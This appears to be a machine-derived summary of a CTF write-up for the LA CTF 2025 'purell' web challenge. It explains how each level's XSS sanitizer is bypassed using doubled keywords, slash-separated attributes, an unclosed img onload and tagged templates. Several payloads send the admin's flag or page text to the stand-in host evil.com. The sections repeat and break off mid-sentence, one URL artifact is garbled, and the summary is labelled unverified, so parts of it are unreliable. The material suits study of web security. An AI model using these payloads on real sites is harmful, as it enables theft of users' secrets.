# purell

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CD469EC173A6E3B0`
> Repository: CUCTF/ctf-writeups
> Original path: lactf-2025/web/purell/purell-writeup.md
> Source: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/lactf-2025/web/purell/purell-writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Lactf 2025
**Difficulty:** 

## Description

Inspired by the sanitization product brand of the same name, *Purell* is a website created for LA CTF 2025 that offers multiple levels of HTML sanitization with the goal of avoiding cross-site-scripting (XSS) from user input. Each level takes the form of a web page featuring a text input box and a submission button. Upon submitting, a GET request is sent to the server, which sanitizes the input and returns a page including the result, as well as a user-unique secret string. Because the transmission method is GET, the text input is passed through the request URL. Methods of sanitization vary between each level, and range from no sanitization at all, to primitive JavaScript detection and block

## Concept

In spite of its presented goal being to showcase its cross-site-scripting mitigation capabilities, all 7 levels of this website are vulnerable to cross-site-scripting. Specifically, it is possible to craft a URL for each level that when rendered will result in arbitrary code being executed in the visitor's browser. This is relevant in this Capture-The-Flag context as it makes it possible to steal a secret that is only shown to the administrator.

## Objective

Reproduce the documented solution for purell and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Level 0
- Level 0 (command 2)
- Level 1
- Level 3

## Phases

### analysis: Level 0

JavaScript filter: (html) => html This level, meant as an introduction, features no protection against XSS. All HTML passed in the URL will be injected into the page as-is. One way to take advantage of this is to simply inject a script HTML tag uses the document.querySelector function to retrieve the secret's container and send it to an attacker-controlled server using fetch as follows: In URL form, this code looks like this: If the attacker can get the website's administrator to visit this URL,

Documented artifact:
fetch('https://evil.com/' + document.querySelector('.flag').innerText)

### analysis: Level 0 (command 2)

JavaScript filter: (html) => html This level, meant as an introduction, features no protection against XSS. All HTML passed in the URL will be injected into the page as-is. One way to take advantage of this is to simply inject a script HTML tag uses the document.querySelector function to retrieve the secret's container and send it to an attacker-controlled server using fetch as follows: In URL form, this code looks like this: If the attacker can get the website's administrator to visit this URL,

Documented artifact:
${page_base_url}?html=alert('https%3A%2F%2Fevil.com%2F'+%2B+document.querySelector('.flag').innerText)

### analysis: Level 1

JavaScript filter: (html) => html.includes('script') || html.length > 150 ? 'nuh-uh' : html Level 1 features the first real attempt at preventing JavaScript injection. If the input html contains the substring script or has a length greater than 150, the input is rejected completely. Note that the substring identification is implemented using JavaScript's includes string method. There are multiple ways to circumvent this protection. For one, the script tag is far from the only way to execute Java

Documented artifact:
fetch('https://evil.com/' + document.querySelector('.flag').innerText)

### analysis: Level 3

JavaScript filter: (html) => html.toLowerCase().replaceAll('script', '').replaceAll('on', '') Level 3 relies on JavaScript's replaceAll string method to replace all occurrences of script and on with the empty string (i.e. removing them from the input). It also converts the entire input to lowercase before executing the replacement, preventing our previous payload from slipping through. We can use this replacement to our advantage by inserting either of these substrings into our script tags such

Documented artifact:
eval(locatioonn.search.split('&a=')[1])

### analysis: Level 3 (command 2)

JavaScript filter: (html) => html.toLowerCase().replaceAll('script', '').replaceAll('on', '') Level 3 relies on JavaScript's replaceAll string method to replace all occurrences of script and on with the empty string (i.e. removing them from the input). It also converts the entire input to lowercase before executing the replacement, preventing our previous payload from slipping through. We can use this replacement to our advantage by inserting either of these substrings into our script tags such

Documented artifact:
${base_url}?html=eval(locatioonn.search.split('%26a%3D')[1])&a=fetch(`https://evil.com/${document.body.innerText}`)

### analysis: Level 4

JavaScript filter: This level features the same checks as the previous, with an additional replacement of all '>' characters with the empty string. This prevents us from closing the script tag, but we can take advantage of the "forgive" nature of modern browsers by instead wrapping the JavaScript code in an image's onload handler, and just never closing the image tag. As it turns out, most browsers will still display the image and execute the onload handler, even if this is not valid HTML.

Documented artifact:
(html) =>
	html
		.toLowerCase().replaceAll('script', '').replaceAll('on', '')
		.replaceAll('>', '')

### analysis: Level 4 (command 2)

JavaScript filter: This level features the same checks as the previous, with an additional replacement of all '>' characters with the empty string. This prevents us from closing the script tag, but we can take advantage of the "forgive" nature of modern browsers by instead wrapping the JavaScript code in an image's onload handler, and just never closing the image tag. As it turns out, most browsers will still display the image and execute the onload handler, even if this is not valid HTML.

Documented artifact:
<img oonnload="eval(locatioonn.search.split('&a=')[1])" src="https://picsum.photos/200/300"

### analysis: Level 5

JavaScript filter: Level 5 differs from level 4 with the addition of a replacement of all spacing characters (regex \s) with the empty string. This means our previous payload would not work anymore as the img tag name would merge with its attributes. However, we can use a little known HTML trick, which is that tag names and attributes can be separated by forward slashes (/) instead of spaces as follows: This will treated by the browser identically to our last payload, without containing any spac

Documented artifact:
(html) =>
	html
		.toLowerCase().replaceAll('script', '').replaceAll('on', '')
		.replaceAll('>', '')
		.replace(/\s/g, '')

### analysis: Level 5 (command 2)

JavaScript filter: Level 5 differs from level 4 with the addition of a replacement of all spacing characters (regex \s) with the empty string. This means our previous payload would not work anymore as the img tag name would merge with its attributes. However, we can use a little known HTML trick, which is that tag names and attributes can be separated by forward slashes (/) instead of spaces as follows: This will treated by the browser identically to our last payload, without containing any spac

Documented artifact:
<img/oonnload="eval(locatioonn.search.split('&a=')[1])"/src="https://picsum.photos/200/300"

### analysis: Level 6

JavaScript filter: Level 6 adds difficulty by also replacing opening and closing parentheses with the empty string, making it tricky to use eval and split. Luckily, JavaScript is a very interesting language with very interesting hidden features, one of which being tag functions. This feature allows us to call functions without using parentheses. For example: is equivalent to The problem is that the first parameter will always be an array. This is not a problem for split, which works with an arra

Documented artifact:
(html) =>
	html
		.toLowerCase().replaceAll('script', '').replaceAll('on', '')
		.replaceAll('>', '')
		.replace(/\s/g, '')
		.replace(/[()]/g, '')

**Expected:** myFunc([ "", " is ", " years old" ], name, age)

### analysis: Level 6 (command 2)

JavaScript filter: Level 6 adds difficulty by also replacing opening and closing parentheses with the empty string, making it tricky to use eval and split. Luckily, JavaScript is a very interesting language with very interesting hidden features, one of which being tag functions. This feature allows us to call functions without using parentheses. For example: is equivalent to The problem is that the first parameter will always be an array. This is not a problem for split, which works with an arra

Documented artifact:
myFunc`${name} is ${age} years old`

**Expected:** myFunc([ "", " is ", " years old" ], name, age)

### analysis: Level 6 (command 3)

JavaScript filter: Level 6 adds difficulty by also replacing opening and closing parentheses with the empty string, making it tricky to use eval and split. Luckily, JavaScript is a very interesting language with very interesting hidden features, one of which being tag functions. This feature allows us to call functions without using parentheses. For example: is equivalent to The problem is that the first parameter will always be an array. This is not a problem for split, which works with an arra

Documented artifact:
eval(locatioonn.search.split('&a=')[1])

**Expected:** myFunc([ "", " is ", " years old" ], name, age)

## Source

- Repository: `CUCTF/ctf-writeups`
- Path: `lactf-2025/web/purell/purell-writeup.md`
- Commit: `735ab9bae56924b6ef14323a8f57b96076d0c19c`
- URL: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/lactf-2025/web/purell/purell-writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
